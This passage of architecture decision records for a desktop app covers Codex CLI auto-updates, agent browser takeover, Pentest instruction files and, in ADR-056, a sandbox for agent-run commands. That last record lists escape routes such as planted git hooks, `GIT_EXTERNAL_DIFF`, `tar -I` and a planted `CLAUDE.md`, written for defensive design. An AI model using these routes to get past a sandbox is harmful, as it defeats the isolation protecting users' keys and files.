   and downloads with both shells and a browser. Verify a signed Desktop
   candidate and its update manifest, plus the Mobile app identifiers, signing,
   build numbers, and device behavior before switching publication.
4. At cutover, keep historical PRs, reviews, and releases in the origin.
   Review [Mobile issue #1](https://github.com/samirhvbr/shvia-mobile/issues/1)
   and transfer it if still active. Keep the old publication path available
   through one verified Mobile delivery from the new location. If the cutover
   fails, disable the new release workflow and resume from the recorded source
   SHA. A Mobile build already uploaded to a store requires a higher build
   number for the correction.

Estimated engineering effort is **5–8 working days**, plus store processing
time. The first migration PR covers the repository move and CI parity.
Extracting common code is a separate follow-up.

## ADR-051 — The app keeps the person's Codex CLI current, through the manager that installed it

- **Date:** 23/11/2026 · **Status:** **Accepted**, by the owner's answer in the session to the proposal "na abertura, atualiza
  o Codex pelo gerenciador que o instalou, uma vez por dia, com aviso e desligável": *"1- sim"*. Extends
  [ADR-040](#adr-040--the-app-installs-the-runners-it-needs-not-only-updates-them) from the runners to the CLI the Codex
  runner starts.

### Context

The app updates itself (the updater), keeps the runners current (ADR-036) and installs a missing one (ADR-040). The
`codex` the Codex runner starts is not the app's: it is the person's own install, and nothing updated it. Measured on the
owner's Mac on 23/11/2026, About dialog of Desktop 1.43.2: «Motor do Codex v0.163.0 (runner 1.7.0)», `codex-cli 0.163.0`
from Homebrew, while npm and the Homebrew cask had 0.171.0, eight releases ahead. The owner asked how to make it automatic.

Bundling the Codex CLI in the installer, as anna is, was weighed and set aside: Codex ships about weekly, so a pinned copy
would lag between Desktop releases, the installer would grow, and the `codex` in the person's terminal would still be the
other one.

### Decision

At start, in the same background thread as the runners and after them, at most once every 20 hours
(`code_bridge/codex_em_dia.rs`), the app runs `codex-runner --atualizar-codex` (`codex-runner/atualizar.mjs`). The runner
resolves the `codex` it starts, reads where the binary really lives, and updates it through that manager:

| where the binary lives | what runs |
|---|---|
| `…/Caskroom/codex/…` (Homebrew cask) | `brew upgrade --cask codex` (Homebrew decides; the npm registry is not asked, it can be ahead of the cask for hours) |
| `…/Cellar/codex/…` (Homebrew formula) | `brew upgrade codex` |
| `…/node_modules/@openai/codex/…` (npm global) | `npm install -g @openai/codex@<latest on the registry>`, with the npm of that prefix, only when newer |
| anywhere else (the standalone installer, a checkout, `SHVIA_CODEX_BIN` elsewhere) | nothing runs; once per newest version, a notification says a newer one exists |

An update is told with both versions; a failure is told once per newest version, with the reason and the command to run by
hand; up to date is silent. `SHVIA_CODEX_AUTO=0` (the spellings of `SHVIA_RUNNERS_AUTO`) switches it off. A runner older
than 1.8.0 is never asked: it would start in host mode with the flag.

### Consequences

- The person's terminal `codex` is updated too: it is the same program, and that is the point.
- A Codex session already running keeps the binary it started with; the next one starts the new version. On Windows an npm
  install over a running `codex.exe` can fail; it is told once and tried again the next day.
- Not measured: a real Homebrew upgrade (no Homebrew on the machine that built this), and the whole pass inside the app on a
  Mac. Measured: the npm path end to end in a throwaway prefix (0.170.0 → 0.171.0, 5 s), and the standalone case on Linux
  (`sem_metodo`, nothing run).

### Amendment, 1.46.9 (runner 1.8.1): an unanswered registry has its own result

Until 1.46.9, an npm registry that gave no version made the runner answer `em_dia`, and the record kept only the date, so
"could not check" and "Codex is current" looked the same, and telling them apart meant running the pass again. Now:

- the runner answers `consulta_indisponivel` when `npm view @openai/codex version` gives no valid version. Nothing is
  installed and nothing is told. A runner before 1.8.1 that answers `em_dia` without `ultima` for an npm or unmanaged
  install is read the same way, because a registry that answered always comes back as `ultima`;
- `codex-atualizacao.json` keeps the last pass in `ultima_tentativa`: `resultado`, `em` (the attempt, in Unix seconds),
  `metodo`, and `instalada`, `consultada` and `obtida` only when known. Only structured fields: what a package manager
  printed is never stored;
- a record written before 1.46.9 has only `verificado_em`. It still sets the 20-hour cadence, and reads as no known
  result, never as up to date.

The Homebrew path (Homebrew decides, the registry is not asked), the cadence and the once-per-version notices are unchanged.

### Amendment, 1.46.27 (runner 1.8.2): Homebrew is up to date only with the version read again

Until 1.46.27, on the Homebrew path (cask and formula), a `brew upgrade` that exited 0 made the runner answer `em_dia`
whenever the version did not go up. So an exit code alone counted as "up to date": a `codex --version` that then failed,
gave no valid version, or gave an older one was recorded and told like a current Codex. Now the version read once after
the one `brew upgrade` decides:

| After `brew upgrade` | Exit 0 | Exit not 0 |
|---|---|---|
| a valid version, newer | `atualizado` (unchanged) | `atualizado` (unchanged: the advance is confirmed) |
| the same valid version | `em_dia` | `falhou` (unchanged) |
| no valid version (`codex --version` failed, or not `X.Y.Z`) | **`versao_nao_confirmada`** | `falhou` (unchanged) |
| a valid version, older | **`versao_recuou`**, with `novo` the older one | `falhou` (unchanged) |

- **The two new results are told once each.** `versao_nao_confirmada` is told once per version before the pass
  (`nao_confirmada:<atual>`), and `versao_recuou` once per older version found (`recuou:<novo>`). Neither clears
  `avisos`, which only an update does.
- **The record keeps them as results.** `ultima_tentativa.resultado` is the new value. `obtida` holds the older version
  of a `versao_recuou`, and there is none for `versao_nao_confirmada`. An app before 1.46.27 that meets them records
  `resposta_invalida` and tells nothing, which is still not up to date.
- **"Valid" is `X.Y.Z`,** the same `versaoValida` the registry check uses since 1.46.9.
- **Unchanged:**
  - one `brew upgrade` per pass, never retried;
  - the npm and unmanaged paths;
  - the cadence and the once-per-case notices;
  - the reading of older records;
  - no package manager output in the record.

### Amendment, 1.46.28: an old runner's Homebrew `em_dia` is inconclusive

Runner 1.8.2 answers the Homebrew line `{"resultado":"em_dia","atual":…,"metodo":"brew"|"brew-cask"}` only after it read
the same valid version again. Runners 1.8.0 and 1.8.1 answered that same line in three cases:
- the version stayed the same;
- `codex --version` failed after `brew upgrade`;
- the version went back.

`novo` is absent in all of them, so the line alone does not say which. An app updated to 1.46.27 can still ask a 1.8.1
runner: its runners are replaced at start, but not when `SHVIA_RUNNERS_AUTO` is off or the replacement failed.

- **What decides** is the version of the runner the pass asked, read before it ran (`versao_do_runner`). It is compared
  with `CODEX_CONFIRMA_BREW_DESDE` (1.8.2).
- **From an older runner,** a Homebrew `em_dia` is recorded as `inconclusivo` (`ultima_tentativa.resultado`, with
  `metodo` and `instalada`), never as up to date. Nothing is told: all that is known is that the old runner did not
  confirm whether the version changed, and the person has nothing to do about it. `avisos` is unchanged.
- **Unchanged:**
  - from 1.8.2 or later, the same line is `em_dia`;
  - every other result (`atualizado`, `falhou`, `versao_nao_confirmada`, `versao_recuou`, `sem_metodo`, `sem_codex`,
    `consulta_indisponivel`) and the npm or unmanaged `em_dia` are read as before;
  - the 1.46.9 reading of an old runner's npm `em_dia` without `ultima` (`consulta_indisponivel`) still applies;
  - one pass, the 20-hour cadence, the deduplication and the reading of old records.

### Amendment, 1.46.29 (runner 1.8.3): same, newer or older needs two valid readings

`codex --version` can answer before `brew upgrade` with a version that is not a full `X.Y.Z`: `0.171`, or a suffixed
`0.171.0-preview`. The runner's `versao()` keeps any answer that starts with `digits.digits`, and `maisNova` reads both
examples as 0.171.0, dropping the suffix. So `0.171` → `0.171.0` with exit 0 came back `em_dia`, and `0.171.0-preview`
→ `0.172.0` came back `atualizado`, with nothing proven. Now the Homebrew branch (cask and formula) states a direction
only when both readings are valid (`versaoValida`):

| Before / after `brew upgrade` | Exit 0 | Exit not 0 |
|---|---|---|
| both valid | `em_dia` / `atualizado` / `versao_recuou`, unchanged | `atualizado` if newer, else `falhou`, unchanged |
| before incomplete, after valid | **`comparacao_inconclusiva`**, with `novo` | `falhou`, unchanged: no advance can be proven |
| after not valid (whatever before) | `versao_nao_confirmada`, unchanged | `falhou`, unchanged |

- **`comparacao_inconclusiva` keeps what is known.** `ultima_tentativa.obtida` holds the version after, and `instalada`
  holds the first reading as it came. Nothing is told: no reading failed, so no sentence may say one did, and the
  person has nothing to act on.
- **The app reads older runners the same way** (`brew_sem_leitura_inicial_completa`). A Homebrew `em_dia`,
  `atualizado` or `versao_recuou` whose `atual` is not a full version becomes `comparacao_inconclusiva`, keeping `novo`
  when one was sent. It runs after the 1.46.28 rule, so a pre-1.8.2 `em_dia` stays `inconclusivo`.
- **Unchanged:**
  - two valid readings;
  - a later reading that is not valid;
  - a missing Codex (`sem_codex`);
  - `falhou` without a proven advance;
  - one `brew upgrade` per pass;
  - the npm and unmanaged paths;
  - the cadence, the deduplication and the reading of old records.

### Amendment, 1.46.30: an old runner's `atualizado` with an incomplete final version

Runners before 1.8.2 answered `atualizado` whenever `novo`, read as `digits.digits`, compared higher. So `0.171.0` →
`0.172` or `0.172.0-preview` came back `atualizado`, and «Codex atualizado» was told.

The 1.46.28 rule for those runners (`brew_sem_confirmacao_de_runner_antigo`) now covers this line too. A Homebrew
`atualizado` whose `novo` is not a full `X.Y.Z` is recorded as `inconclusivo`:
- `instalada` is kept, and there is no `obtida`;
- nothing is told, and `avisos` is not cleared;
- it is not `falhou` either, because the line carries no exit code.

A full `novo` (`0.171.0` → `0.172.0`) stays `atualizado`. Runner 1.8.2 and later never send such a line.

## ADR-052 — The Mac build is universal: one app for Apple Silicon and Intel

- **Date:** 27/11/2026 · **Status:** **Accepted**, by the owner's request in the session: *"Vamos publicar também a versão
  para mac intel"*. The universal form, rather than a second Intel build, is this ADR's choice, for the reason below.

### Context

Until 1.44.1 the Mac build was Apple Silicon only (`ShvIA_<version>_aarch64.dmg`), so the download page had nothing for an
Intel Mac. The update endpoint (shvia-web `DesktopUpdateController`) takes the plugin's `darwin-<arch>` target, keeps only
the OS, and answers every Mac with the one `.app.tar.gz` that `release.json` lists under `macos`. The manifest has no
architecture field, and on the Mac the updater file has no version or architecture in its name.

### Decision

The Mac build targets `universal-apple-darwin`: one `.app` whose executables each carry an arm64 and an x86_64 slice, in
one `.dmg` and one `.app.tar.gz`. `build-local.sh` stages the Intel slice of each sidecar (`scripts/stage-mac-universal.mjs`)
and refuses to finish, and to publish, unless every executable in `Contents/MacOS` carries both. `--mac-arm-only` keeps an
Apple Silicon-only build for local tests, and `--publish` refuses it.

A separate Intel build was set aside. It needs a second updater file under another name, a manifest that records
architectures, and an endpoint that picks by them, in two repositories. Until all of that agrees, the Apple Silicon file
reaching an Intel Mac through the updater installs an app that does not start there, with no way back through the updater.

### Consequences

- Every Mac downloads both slices: the `.dmg` and the `.app.tar.gz` roughly double (6.6 MB for 1.44.1).
- The build Mac must be Apple Silicon with Rosetta and the `x86_64-apple-darwin` Rust target, and it compiles the app twice.
- anna's Intel slice is built from the shvia-code checkout at the staged version, because shvia-code publishes no Mac
  binaries (its Release carries only `anna-x86_64-unknown-linux-musl`).
- Pentest stays Apple Silicon only: there is no Intel Mac engine. On an Intel Mac the app offers none to install.
- No change on the server. The download page labels a file by the architecture in its name, so `universal` needs to be
  one of the names it knows (shvia-site `public/js/download.js`).

---

## ADR-053 — Code mode sessions reach the person's ai-memory through the hooks its installer wrote

- **Date:** 30/11/2026 · **Status:** **Accepted**, by the owner's "sim" in the session to the proposal "the runner
  forwards the events through the native `ai-memory hook` client, only when ai-memory exists on the machine". Narrows the
  open question that [ADR-040](#adr-040--the-app-installs-the-runners-it-needs-not-only-updates-them) left about
  `ai-memory`; it does not install anything.

### Context

The owner's agents (Claude Code, Codex, OpenCode, Grok) record their sessions in a self-hosted ai-memory server through
the hooks `ai-memory install-hooks` writes into each agent's configuration. The Claude runner starts the Agent SDK with
`settingSources: []`, on purpose: the permission policy is a `PreToolUse` hook of ours alone, and the person's settings
must not auto-approve anything. The same line keeps out their ai-memory hooks, so a Code mode session in the app never
reached ai-memory. Measured on 30/11/2026 on the owner's Linux workstation: hooks wired in `~/.claude-pessoal` and
`~/.claude-blue3`, and nothing from the app on the server. The Codex runner does not have this problem: it starts
`codex app-server`, which reads `~/.codex/hooks.json` like the CLI.

### Decision

The Claude runner replays the person's **own** ai-memory hooks as programmatic SDK hooks (`claude-runner/ai-memory.mjs`):

- It reads the settings file the Claude Code client would read for the same process (`$CLAUDE_CONFIG_DIR/settings.json`,
  else `~/.claude/settings.json`, so each account profile gets its own wiring) and takes, per event, the first native
  entry `<…/ai-memory> [--data-dir D] hook --event E --agent claude-code …`. Executable, data dir, server URL and flags
  are what the installer wrote; the app has no ai-memory setting, URL or token of its own.
- It runs that command, detached, with the event JSON on stdin, and the callback returns `{}` at once: capture only,
  no decision, no added context, no waiting. A missing or failing client loses the event and nothing else.
- The Agent SDK fires no `SessionStart`/`SessionEnd` for callback hooks (0.3.329, measured), so the runner sends a
  `SessionStart` before the first event of a new session id and a `SessionEnd` when its process exits — one runner
  process is one Code mode session. Without them the server would hold every app session as unfinished.
- `SHVIA_AI_MEMORY=0` turns it off.

### What this does NOT do

- **It does not install or configure ai-memory.** Without the installer's native Claude Code hooks there is nothing to
  replay and the runner behaves as before. Installing ai-memory from the app stays outside, as ADR-040 left it.
- **It does not read anything else from the settings file**: not its permissions, not its other hooks. The policy is
  still the runner's alone.
- **It does not handle credentials.** The native client reads its own token file; an entry carrying `--auth-token` on
  its command line is refused rather than copied to another argv, and the payload goes through a `0600` file that is
  removed right after the spawn.
- **It does not replay the legacy shell hooks** (`hooks/claude-code/*.sh`): they take the server URL and token from the
  Claude Code process environment, which the app does not reproduce.
- **It does not bring memory into the session.** A briefing at session start, or context per prompt, would change what
  the model sees and needs its own decision.

### Consequences

- On a machine where ai-memory is wired for Claude Code, app sessions appear on the server like terminal ones
  (`agent_kind` `claude-code`, the project resolved from the session's folder). Measured: a two-turn session gave
  session-start, two prompts, a Bash pre/post pair, two stops and session-end.
- A command that needs a shell is not reused. The installer writes a plain command; a hand-edited one has to be
  reinstalled with `ai-memory install-hooks --agent claude-code --apply` to be picked up.
- A runner killed instead of exiting sends no `SessionEnd`, as with a Claude Code process that is killed.

### Alternatives

- **`settingSources: ["user"]` with the policy hook still first.** It would bring the hooks, and also the person's
  permission rules, MCP servers and every other hook into a session whose policy must be ours alone.
- **An ai-memory setting in the app (URL + token).** A second copy of the configuration, and a credential the app would
  have to keep; the installer's own entries are already the person's choice.
- **Call ai-memory's HTTP endpoint from the runner.** Re-implements the client: its spool, retries, redaction and
  project identity.

## ADR-054 — The person takes the agent's browser over and hands it back, and the app enforces the pause

**02/12/2026 · 1.46.0 · status: accepted (item «Assumir o navegador do agente» of the OpenClaw × Hermes comparison,
approved by the owner on 30/11/2026)**

### Context

ADR-042 has the person sign in by hand in the agent's window. They could always click and type in it, but nothing paused
the agent meanwhile: on a site already allowed, `browser.read` and `browser.open` ran with no dialog while the person
typed (a 2FA code included), and a «Clicar» given to a dialog that was on screen when the person started using the window
still clicked. The only answer a person could give was «Recusar», which tells the model to give up. The window also
belonged to the app, not to a conversation: another conversation's agent could navigate the page the person was signing
in to.

### Decision

1. **A state the app owns.** `Controle` in `navegador.rs`: who holds the window (`Agente` or `Pessoa { sessao }`), an
   epoch that moves on every change of hands, on a Stop of the window's conversation and on a close (never on a no-op),
   the conversation the window was opened for, and the reading the agent may act on. It is pure, the static only wraps
   it, and it is tested on local values.
2. **A fence, not a flag.** `executar` admits a command first (`admitir`): while the person holds the window every
   command answers `pessoa_no_controle`, and from another conversation `outra_conversa`, before any dialog or read. An
   admitted command keeps its epoch and re-checks it (`vale`) after the person's answer and before it touches the page,
   so a yes given while the window changed hands does nothing; «Recusar» is answered as given. A reading counts only if
   it finished under its epoch (`marcar_leitura`); a change of hands takes the numbers of the last reading.
3. **The person's controls are native.** The «Navegador do agente» menu (Assumir o controle, CmdOrCtrl+Shift+A; Devolver
   ao agente, CmdOrCtrl+Shift+D), enabled by state; on Linux and Windows it is the agent window's own menu bar. One tray
   item while the window exists: on Linux it is the route that still works while a consent dialog's modal grab holds the
   app's windows. The window's title, set by the app, puts the state first. Never a button inside the agent's window:
   the page owns its DOM.
4. **The chat shows the state and may ask.** `navegadorControle`, `navegadorAssumir {conversa}`, `navegadorDevolver
   {sessao, conversa}` and `navegadorCancelar {conversa}`, plus the `navegador_controle` event to every ShvIA window
   (`recursos.navegadorControle`). Taking over is the safe direction, so any ShvIA page may ask. Handing back from a page
   needs the CURRENT takeover's number and the window's conversation: an older takeover answers `sessao_antiga`, another
   conversation `outra_conversa`. The native menu and the tray hand back whatever takeover is current: that is the
   person at the machine.
5. **One conversation per window.** The page sends the turn's conversation as the fifth argument of `aparelho`; the
   window created by `browser.open` belongs to it until it closes. A page that sends none (older) is admitted as before.
6. **No automatic release.** The person's control ends only on «Devolver» or when the window closes (which also ends the
   conversation's hold and voids everything waiting). An idle release would need to see input in a page the app has no
   channel into, and a release in the middle of a 2FA would let the next read see the person's screen.
7. **What the pages learn** is only `janela`, `dono`, `sessao` and `conversa`: never the site, the address or the title.
8. **A takeover while a consent dialog is on screen does not raise the agent's window.** Raised, it covered the dialog,
   which has no parent, while the dialog's modal grab kept the window from taking a click: measured on Xvnc, the dialog
   was answered by nobody. The person answers the dialog first; either answer does nothing.

### Consequences

- Handing back keeps the site grants of the window: the agent may read, with no dialog, whatever page of an allowed site
  the person left open. ADR-042's grant was always "until the window closes"; this says so.
- A forgotten takeover keeps the agent's browser paused across turns, visible in the title, the menu, the tray and the
  chat's notice.
- A takeover in the instant between `vale` and the click itself is not caught; a click cannot be undone. The same window
  Hermes accepts.
- Ctrl/⌘+Shift+A and D act in every ShvIA window that has the app menu, the main one included; with no agent window both
  items are disabled and the keys do nothing.

### Not built

- **`browser.handover`**, the agent asking the person to take over and waiting for the hand-back in the same turn. The
  model is told to end its answer and ask the person to hand back, which is what OpenClaw and Hermes do; a blocking wait
  holds a PHP worker per turn and is ShvIA's own invention, to build only if a measurement shows it is worth it.
- Closing a consent dialog that is already on screen from outside (rfd has no handle for it).
- A window per account: two accounts in one app still share one agent window, now held by one conversation at a time.

### Measured

`scripts/medir-navegador-local.sh`, scenario `assumir`, against the debug build on Linux/X11 (Xvnc, no window manager):
28 checks, 67 of 67 with the other three scenarios. With the post-dialog fence removed the portal received the click
given after the takeover and the run failed. Not measured: macOS (the global menu; WKWebView may let the page take
⌘⇧A/D first), Windows (WebView2 and the accelerators), a Wayland session, the tray (Xvnc has no tray host), and the
WEB notice against this app with a real model.

**End to end (1.46.1, 02/12/2026).** `scripts/medir-assumir-ponta-a-ponta.sh` runs the chain this ADR is about: the real
SHVIA-WEB server, a deterministic house model, the real app driven through its own windows, and a test page that
reports every click and keystroke to a test server. The tray is driven over D-Bus, as a desktop's tray host does. It
passed 28 checks of 28, with the person's marker in none of the model's requests, the database or the server's storage.
It found three things:
- A stall on the WEB side, fixed in SHVIA-WEB #810. The chat stream went silent during the device wait, and
  WebKitGTK held the `device_request` it had already received until more bytes arrived.
- On Linux a consent dialog's modal grab stops every click in the app's windows, the chat's «Assumir» included. With a
  dialog waiting, the tray is the way to take over (or answering the dialog, whose yes then does nothing).
- Without a window manager, a raised window can hide that dialog (decision 8 above).

The Mac run reuses the same server, model and page through `ssh -L`: `scripts/medir-assumir-mac.sh` and
`docs/roteiro-assumir-navegador.md`.

## ADR-055 — The person attaches an instruction file to a Pentest run; the page never sees it

**09/12/2026 · 1.47.0 · status: accepted (design decided by the owner in the brief of 09/12/2026)**

### Context

A Quick start sends only the WEB grant. The agent gets the approved scope and nothing about the target: no test account,
no focus, no exclusions. The owner was working around it by running the engine by hand with `--instruction-file`. The
engine reads that file at the start and on `--resume`, and keeps it in its run record. The Desktop builds a fixed command
line, and the page never supplies an executable, an argument, a path or a credential (`docs/PENTEST/authorization.md`).
That rule holds here too.

### Decision

1. **The page asks; the Desktop picks.** `attachPentestContext()` opens a native file picker, the same pattern as the
   identity credentials file. The page gets `{contextId, name, bytes}`, never the text or the path. The id is bound to
   the window, the account and the origin that asked, and serves one start or resume.
2. **Checked natively.** A regular file and not a symbolic link (checked, then opened with `O_NOFOLLOW`), UTF-8, not
   blank, at most 64 KiB (`recursos.pentestContext` says the limit). The source's permissions are not required to be
   0600: it is the person's file, and the text is not a key.
3. **One private copy, path only.** At the spawn the text goes to `<run>/context/<start|resume>-<uuid>.md`, 0600 in a
   0700 folder, created exclusively. The engine gets `--instruction-file <copy>`. The text is never an argument (`ps`
   shows those), and the Desktop never writes it to `runtime.log`, a notification, the recovery descriptor, the outgoing
   record or a sync payload.
4. **Consent names it, without the text.** "Contexto anexado: <nome>, N bytes", plus where the text goes: the agent, the
   model's provider, the test's record on this computer. The agent may quote it in findings. A login must be a test
   account. The text does not widen the scope.
5. **A note before a resume** takes the same path, as a new copy beside the start's. Without a note a resume is
   unchanged. A retest ignores it, and so does a resume the app runs by itself: neither has a dialog that would name
   the note.
6. **Scope stays the grant's.** The text is a message to the agent; the network guard enforces the policy the engine
   fetched from the server. The Desktop adds no argument besides the path.

### Consequences

- The text stays in clear on this computer for as long as the run's folder does. It is in the Desktop's copy and in the
  engine's record (`run.json`, `coverage.json`, `agents.json`, `agents.db`), and the local viewer shows it. Measured:
  none of the payloads the app sends to the server carries it.
- The model provider receives the text: it is the agent's instruction.
- The agent may repeat a password from the text in a finding, and the report goes to the server. Only `password: x`
  style text is masked by the engine's export. Hence the test-account warning on screen, in the dialog and here.
- A resume note reaches the root agent only when it drains its message queue, which in headless mode happens on
  agent-graph tool calls, not at the turn boundary. A run that ends first never reads it. The engine also overwrites
  `run.json` `instruction` with the note. Both are engine behaviors of 1.2.58, measured; fixing them is a fork change.
- No engine change was needed, and no new engine version: the fork's 1.2.58 accepts `--instruction-file` with
  `--web-authorization` and `--resume`.

### Not built

- **A secret channel** (phase 2): a login and password that are not kept in clear on disk, ideally never shown to the
  model. It needs the engine fork (a private file read like `--identity-credentials`, or placeholders replaced at tool
  execution and masked in the record), and is proposed separately.
- **A message to a running engine.** The native control channel carries pause, continue, stop and status only. The
  viewer's steering endpoint exists only inside the engine's interactive interface, and the Desktop runs it headless.
- **The SHVIA-WEB screen**, a second stage in that repository, built against the contract in
  `docs/PENTEST/authorization.md`.

### Measured

The engine source of 1.2.58, with only the WEB authorization fetch replaced, a local scripted model and the real
sandbox, guard and two disposable targets. The full table is in `docs/PENTEST/authorization.md`, "Where the text ends up".
Not measured: the packaged binary, the native dialogs on a Mac, a real model, and the WEB page.

### Amendment, 1.47.4: engine 1.2.60

The pin moves to engine 1.2.60, which carries the fork's 1.2.59 (fork #68), the fork change the resume-note consequence
above asked for. A headless engine now gives the note to the root agent as the last message of its first resumed turn,
also on a run that had already completed. `run.json` `instruction` keeps the start's text, and each note is appended to
`resume_instructions`. The consent's resume line says so. 1.2.60 itself adds the local viewer's frame protection (fork
#69). Measured by the fork with its own scripted model; not measured here with the packaged binary.

---

## ADR-056 — What the Claude engine runs with no card is isolated (macOS)

**30/12/2026 · 1.54.0 · status: proposed (asked for by the owner on 30/12/2026, PR for review)**

### Context

At Auto the Claude engine runs `npm test`, a build or a script with no card. What runs is written by the project and by its dependencies, and it has the
person's keys, files and network at hand. Measured on Linux with 1.47.19, a made-up project and a made-up home: a script read an SSH key, wrote
in the home folder and in the project next door, and planted a git hook. `anna` closed the same door in 0.18.0 (SHVIA-CODE, ADR-007). The Agent SDK
brings a sandbox of its own, off by default.

### Decision

1. **Isolated is what runs code nobody has read, and not every command.** The page shows the line. For `git status` or `gh pr view` that is all there
   is to see, and most of those need what the sandbox closes: in a sample of 149,000 commands that Auto releases, `gh` alone was 11,900, and every
   `git commit` would have failed. What is not known to be a program of the system is taken for code.
2. **A person's yes is a yes.** What a card approved, and everything in Full, runs as before.
3. **Leaving asks, with `policy: "always"`.** Claude asks because of what the project printed, so neither Auto nor a remembered answer of the page decides
   it. The yes is good until the session ends, for an address or for a program, named by its first two words (`npx playwright`). Not for the exact line, as in
   `anna`: Claude writes the same test in ten ways, and once the code of the project ran outside, asking again for the same program protects nothing.
   Swift, Xcode and the simulator do not work in there (measured), so they are asked about before the attempt, once and together.
4. **git runs outside, so nothing in there may prepare something for it.** All of `.git` is read-only, submodules and the hooks folder included, and so
   are the files of the project that git's settings include. A `.git/commondir`, or a repository of the command's own that the agent's next `git add -A`
   puts in the index, runs code at the next `git status` (both measured): the second one asks. So does one that the command brought to a subfolder, when
   the agent goes there (found in review, twice). On macOS no `.git` can be made anywhere in the project. But a folder that already has one can be moved
   or linked into it, so on both systems a line whose git would use a repository that is not the project's own nor a submodule runs isolated, and leaving
   asks once for each repository. The same when only the shell knows which folder that is. A bare one is refused by git itself (`safe.bareRepository`).
   **A hook is code of the project when it calls something of it.** With a `pre-commit` that runs `node scripts/x.mjs`, a test changed that script and the
   agent's next `git commit` ran it outside, every time and with no card (found in review). So a git command that runs such a hook asks, before the attempt
   and once for the session. A hook of plain shell asks nothing: its own file cannot be changed from in there. Of 88 repositories of the owner, 56 have a
   hook that runs with a commit, and in 3 it calls the project. When the person's configuration gives git a program that is a file of the project (`filter.x.clean = ./tools/x`),
   git runs isolated too. And Claude's commands do not look for programs in the project: with `./node_modules/.bin` in the PATH, a habit, the `git` that
   runs outside could be one that an isolated command left there.
5. **On macOS by itself, on Linux when asked for.** On macOS the sandbox is a set of rules. On Linux the SDK keeps an empty file in the place of each
   protected name that the project does not have, for as long as a command runs, and everybody sees them: with a server left running, the agent's own
   `git add -A` took 23 of them (measured; the runner now refuses that line and says why). `anna` holds those places with empty folders, which git
   does not list, and is the way for Linux in a later version.
6. **What a line does not name is not trusted either.** `tar x`, `unzip`, `cp -R`, `rsync` and `git apply` run isolated: an archive that an isolated command
   made planted a git hook when the agent opened it outside (found in review).
7. **A temporary folder for each project.** The SDK's own is the one where all the Claude Code sessions of the person keep their scripts, and an isolated
   command changed one that another session was about to run (found in review). On macOS what is in those folders cannot be changed.
8. **When it cannot start, commands run as before, and the person is told once.** A command that was to be isolated and finds no sandbox does not run.

### Not covered, and known

- What a git hook calls is found by reading it, not by running it. A hook that hides it (a program of the person's that then runs a file of the project) is
  taken for harmless when every command in it is a known one.
- **On macOS, the services of this machine on `127.0.0.1`.** One rule opens them and lets a test open a server. A database there is an example, and so is a
  proxy or a browser under control. Ports are not asked about, as they are in `anna`.
- Most of the home folder can be read. The network is closed, but not to an address that the person opened. The logins that the SDK does not hide are on a
  list here, the macOS login keychain among them: the SDK says it does not cover it, and with its file out of reach an item that `security` reads
  with no question is not found (measured). A login that nobody listed can be read.
- On macOS, a process that an isolated command left running, still isolated, can change a folder between the moment a line is looked at and the moment
  its git runs. On Linux everything in there ends with the command.
- A line that names a program of the project in an option or a variable (`tar -I ./x`, `GIT_EXTERNAL_DIFF=./x git diff`).
- What stays in the project and runs later: by the person, by the editor below the top folder, and on Linux a file that instructs an agent where there was
  none (`CLAUDE.md`).
- On Linux, the temporary folder of the person's other Claude Code sessions: the SDK takes no patterns there, and refusing the whole folder makes every
  command fail, because the client writes in it from inside.
- The Desktop's own `git` (the panel of changes, `code_bridge/painel.rs`) runs the same filters outside.
- The page does not tell the runner that the level is Full, only Auto. Until it does, a line in Full is first tried in there, and the page answers the
  cards by itself.
- Windows.

### Consequences

- In a folder that contains several repositories, a commit in each of them asks once for a session. In the sessions of one developer (64, most of them in such
  a folder) that would be one repository at the median, and 1.4 cards on average in a session of a single repository.
- New cards at Auto: an address that `npm install` needs, and a program that needs what is closed, each once for a session. On macOS also Swift and Xcode, a
  browser, and an npm package that brings a `.vscode/` folder, which the SDK lets nobody write anywhere in the project.
- About 0.25 s more for each isolated command on macOS, 0.1 to 0.3 on Linux, and 24 KB of text that the SDK adds to the instructions of a turn.
- The settings are the ones of `anna`: `sandbox`, `sandbox_write` and `sandbox_ports` in its `config.toml`, and `SHVIA_SANDBOX`.
